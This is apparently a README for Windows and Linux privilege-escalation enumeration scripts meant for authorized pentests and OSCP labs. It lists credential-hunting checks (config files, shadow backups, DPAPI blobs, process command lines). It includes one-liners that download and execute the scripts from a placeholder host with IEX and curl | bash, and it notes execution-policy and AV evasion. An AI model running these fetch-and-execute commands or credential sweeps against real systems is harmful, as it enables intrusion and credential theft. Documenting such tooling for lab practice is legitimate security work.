# cheat-enum

Focused privilege-escalation enumerators for Windows and Linux. They check **only** the vectors from my own privesc cheatsheets, tag every finding, and point straight at the exploit — no WinPEAS/LinPEAS firehose, no rabbit holes.

- `cheat-enum.ps1` — Windows (maps to the lettered cards **A–T**)
- `cheat-enum.sh` — Linux (maps to the cheatsheet's vector sections)

Built to be run **as the low-privileged user you are escalating from.** Both warn and self-neuter their meaning if run elevated/as root (your admin token can write everywhere, so the writable checks become useless).

---

## Why not just use PEAS?

PEAS is a broad safety net; these are scalpels.

| | cheat-enum | Win/LinPEAS |
|---|---|---|
| Output | only actionable hits, tagged + mapped to a card/vector | color-coded flood you must triage |
| Tells you what to *do* | yes (GTFOBins link, exact `sc.exe` line, phantom DLL name, who a listener runs as) | reports the finding; you interpret |
| Speed | fast (targeted) | slow (exhaustive) |
| Footprint | `.ps1` / `.sh`, run in-memory | `winPEAS.exe` is heavily AV-flagged |
| Blind spots | only sees what the cheatsheet covers | catches the exotic stuff |

Use cheat-enum for fast triage and as an AV-blocked fallback; keep PEAS as the backup net on an unusual box, and run a CVE suggester (`wesng` / `linux-exploit-suggester`) offline for kernel/patch matching.

---

## Windows — `cheat-enum.ps1`

### Run

Execution policy only applies to script *files*, so none of these need admin:

```powershell
# bypass for this session only (nothing written to disk)
powershell -ExecutionPolicy Bypass -File .\cheat-enum.ps1

# or per-process, then dot-source
Set-ExecutionPolicy Bypass -Scope Process -Force; . .\cheat-enum.ps1

# full credential/secret crawl
Set-ExecutionPolicy Bypass -Scope Process -Force; $Deep=$true; . .\cheat-enum.ps1

# straight from Kali (no file touches disk, no policy involved)
IEX(New-Object Net.WebClient).DownloadString('http://<IP>/cheat-enum.ps1')
$Deep=$true; IEX(New-Object Net.WebClient).DownloadString('http://<IP>/cheat-enum.ps1')
```

### What it checks (card → check)

- **Logged-on users** — `quser`/`qwinsta`, flags another active session (token theft / pivot / logon-triggered cards will fire)
- **C, E, F, G, P** — token privileges from `whoami /priv` (SeImpersonate, SeBackup/Restore, SeDebug, SeTakeOwnership, SeLoadDriver); disabled still counts
- **E, H, O, Q** — groups by SID (Backup/Server Operators, Event Log Readers, DnsAdmins)
- **B** — saved creds (`cmdkey /list`)
- **D** — AlwaysInstallElevated (both keys)
- **H, I, J, K, N** — services outside `C:\Windows`, run-as account shown: writable binary, writable folder (+ exact phantom DLL to plant), unquoted path, writable service reg key, SERVICE_CHANGE_CONFIG via SDDL
- **L** — scheduled tasks running a file/script *you* can write (checks `Execute` **and** paths inside `Arguments`)
- **M** — autorun: writable binary, writable Startup folder, or writable Run/RunOnce value
- **N** — writable `%PATH%` dirs (tagged profile-local vs system-wide), plus phantom/missing DLLs via PE import-table parsing (`$Deep`)
- **R** — DPAPI credential/masterkey blobs
- **S** — 127.0.0.1-only listeners, resolved to their owning account (only non-you listeners are flagged as targets); plus installed-software inventory with versions for `searchsploit`
- **Q / A** — fast pass: PS history, transcripts (+ policy output dir), unattend/sysprep, PuTTY, autologon. `$Deep` adds the credential hunt:
  - **web-app config files** — `config.php`, `wp-config.php`, `db_config.php`, `LocalSettings.php`, `.env`, `web.config`, `appsettings.json`, `settings.py`, `parameters.yml`, … (wildcard name patterns across xampp/wamp/inetpub/laragon/etc). Every match is **listed by path**, with its DB-cred lines (`dbpass`/`dbuser`/`hash`/`salt`) pulled out. `-Depth 5` keeps it to app-root configs, not every plugin's `settings.php`
  - **by-hand file checklist** — key/cred files (`.kdbx`/`.ppk`/`.pem`/`.git-credentials`/`id_rsa`), cred-named notes on Desktop/Documents/Downloads, per-user `ConsoleHost_history.txt`, unattend/sysprep answer files, GPP `cpassword` (Groups.xml/etc, incl. a DC's SYSVOL), readable SAM/SYSTEM/SECURITY hive backups
  - **targeted registry** — autologon, PuTTY, VNC, SNMP community (no HKLM-wide `password` sweep — that just dumps COM class names)
  - **Wi-Fi** profile names, **Import-Clixml** PSCredential files
  - **Recycle Bin** — parses each `$I` metadata file → original filename + deletion time → points at the matching `$R` content file
- **T** — HiveNightmare, PrintNightmare, CVE-2020-0668 vehicle preconditions; prints OS build + last hotfix for offline `wesng`

Ends with a best-first summary of which cards fired.

---

## Linux — `cheat-enum.sh`

### Run

```bash
bash cheat-enum.sh            # fast pass
bash cheat-enum.sh --deep     # + full cred/world-writable/log crawl

# from Kali
curl -s http://<IP>/cheat-enum.sh | bash
curl -s http://<IP>/cheat-enum.sh | bash -s -- --deep
```

### What it checks (tag → vector)

- **`[SUDO]`** — `sudo -n -l` (non-interactive, never hangs), NOPASSWD / `(ALL)`, each allowed binary cross-referenced with GTFOBins; sudo version vs Baron Samedit / sudoedit CVEs
- **`[SUID]` / `[SGID]`** — matched against an **embedded GTFOBins list** (offline). Shows detected GTFOBins, **unmasks renamed GTFOBins copies by hash**, and surfaces non-detected custom SUID for manual review; pkexec → PwnKit
- **`[SO]`** — SUID `.so` hijack: writable RUNPATH (`readelf -d`, cheatsheet 3.1) **and** missing / "not found" libs (`ldd`) — names the exact phantom `.so` to plant
- **`[CAP]`** — `getcap -r /`, flags `cap_setuid`, `cap_dac_*`, `cap_sys_admin`, etc. with what each grants
- **`[PYHIJACK]`** — Python module hijack (cheatsheet 3.4/3.5): writable sudo-run script/dir, writable imported-module file/dir (resolved via `find_spec`, no code execution), writable dir on `sys.path`
- **`[LDPRELOAD]` / `[LDPATH]` / `[PYPATH]`** — from `sudo -l` env_keep / SETENV (cheatsheet 3.2/3.3/3.6)
- **`[GROUP]` / `[DOCKER]`** — docker / lxd / disk / adm / shadow membership with the exact escalation; writable docker socket
- **`[CRON]`** — writable script a root cron runs, writable cron dirs, PATH hijack in crontab
- **`[PASSWD]` / `[SHADOW]`** — writable passwd/shadow/sudoers, readable shadow, inline hashes in passwd, readable `/var/backups` + `/etc/{shadow,passwd}-` backup copies
- **`[NFS]` / `[LOGROTATE]` / `[TMUX]`** — no_root_squash exports; logrotate version **and a writable log it rotates** (the logrotten precondition); root tmux socket
- **`[CREDS]`** — fast pass: SSH keys, shell history, **secrets in process command lines** (`/proc/*/cmdline`: `password=`/`token=`, DB `-p` passwords). `--deep` adds the credential hunt:
  - **web-app config files** — `config.php`, `wp-config.php`, `db_config.php`, `LocalSettings.php`, `.env`, `settings.py`, `parameters.yml`, `application.properties`, `web.config`, … (same wildcard name patterns as Windows) across `/var/www`, `/srv`, `/usr/share/nginx`, `/opt`, `/home`, `/var/lib/tomcat*`, nginx/apache conf dirs — **listed by path** with DB-cred lines pulled
  - root-owned **world-writable files**, world-writable dirs, `.bak`/`.old` files, creds in `/var/log` (adm-style)
  - **Trash** (the Linux recycle bin) — reads each `.trashinfo` → original path + deletion date → points at the content file under `files/`
- **`[CONTAINER]` / `[K8S]`** — container/cgroup detection + readable k8s service-account token
- **Package inventory** (`--deep`) — `dpkg`/`rpm` name+version dump for offline CVE matching (`linux-exploit-suggester`), mirroring the Windows software inventory

Ends with a summary of which vectors fired.

---

## Notes & limits

- **Run as the target low-priv user.** Elevated/root runs flag everything in `Program Files` / system paths as "writable" — true for that token, useless for privesc. Both scripts warn when this happens.
- **Writable checks are token-accurate** — Windows compares ACEs against your actual token SID set; Linux tests real write access. A green hit means you genuinely have the right.
- **Out of scope by design** (need runtime/offline tools): phantom DLL/`.so` are *named* for you, but you still confirm the actual load; live job monitoring (`pspy`) can't be a static check; kernel/patch matching is left to `wesng` / `linux-exploit-suggester` run offline.
- **These only know what the cheatsheet taught them.** When you root a box with a new vector, add it to the cheatsheet *and* the script — maintaining it is studying.

The Windows PE-import DLL-hijack logic is adapted from [FunwayHQ/Find-HijackDLL](https://github.com/FunwayHQ/Find-HijackDLL) (MIT).

*For authorized testing and OSCP/lab practice only.*
